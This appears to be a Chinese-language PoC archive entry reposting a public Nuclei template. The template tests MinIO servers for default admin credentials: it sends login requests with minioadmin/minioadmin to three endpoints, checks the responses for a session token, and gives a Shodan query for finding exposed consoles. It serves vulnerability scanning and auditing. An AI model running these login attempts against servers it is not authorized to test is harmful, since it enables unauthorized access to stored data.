---
title: 'minio-default-login: Minio - Default Login'
cve: ''
severity: 高危
type: ''
vendor: minio
product: minio
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/minio/minio-default-login.yaml
biupoc_url: https://poc.biu.life/ti/-yxXCIkIoHE9DmEnb4Il_0PEJC2ADajqf92307e-udx2QCE3rxlYuc4gsT5qaeKegK9MdNbLlh6X
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/minio/minio-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/minio_default_login/
- https://github.com/minio/minio/discussions/19795
- https://wiki.archlinux.org/title/MinIO
- https://docs.min.io/aistor/reference/aistor-server/settings/root-credentials/
- https://forum.cloudron.io/topic/11083/can-t-login-using-default-password
- https://www.reddit.com/r/minio/comments/16iqa2t/login_credentials_in_etcdefaultminio/
- https://github.com/minio/minio/issues/18665
- https://docs.min.io/aistor/administration/iam/identity/
- https://stackoverflow.com/questions/67285745/how-can-i-get-minio-access-and-secret-key
---

# minio-default-login: Minio - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-yxXCIkIoHE9DmEnb4Il_0PEJC2ADajqf92307e-udx2QCE3rxlYuc4gsT5qaeKegK9MdNbLlh6X) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：minio
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Minio default admin credentials were discovered.

## PoC

```yaml
id: minio-default-login

info:
  name: Minio - Default Login
  author: pikpikcu
  severity: high
  description: Minio default admin credentials were discovered.
  reference:
    - https://docs.min.io/docs/minio-quickstart-guide.html#
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:minio:minio:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    shodan-query: title:"MinIO Console"
    product: minio
    vendor: minio
  tags: default-login,minio,vuln

http:
  - raw:
      - |
        POST /api/v1/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"accessKey":"{{username}}","secretKey":"{{password}}"}

      - |
        POST /minio/webrpc HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"id":1,"jsonrpc":"2.0","params":{"username":"{{username}}","password":"{{password}}"},"method":"Web.Login"}

      - |
        POST /minio/webrpc HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"id":1,"jsonrpc":"2.0","params":{"username":"{{username}}","password":"{{password}}"},"method":"web.Login"}

    payloads:
      username:
        - minioadmin
      password:
        - minioadmin
    attack: pitchfork
    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "uiVersion", "token") && contains(content_type, "application/json") && status_code == 200'
          - 'contains(header, "Set-Cookie: token=") && status_code == 204'
        condition: or
# digest: 4b0a00483046022100830840ca8fe6bbf1e4e7eb53c5730117bacaadb66a2af49068f6a4938308f09c022100d073d93c5761dc7d36860fc2471c28c43e6455b609f52228926ea3d0b42aec4a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_minio-default-login-minio-default-login.yaml`](../../pocs/2025/2025_minio-default-login-minio-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/minio/minio-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/minio/minio-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/minio_default_login/
- https://github.com/minio/minio/discussions/19795
- https://wiki.archlinux.org/title/MinIO
- https://docs.min.io/aistor/reference/aistor-server/settings/root-credentials/
- https://forum.cloudron.io/topic/11083/can-t-login-using-default-password
- https://www.reddit.com/r/minio/comments/16iqa2t/login_credentials_in_etcdefaultminio/
- https://github.com/minio/minio/issues/18665
- https://docs.min.io/aistor/administration/iam/identity/
- https://stackoverflow.com/questions/67285745/how-can-i-get-minio-access-and-secret-key
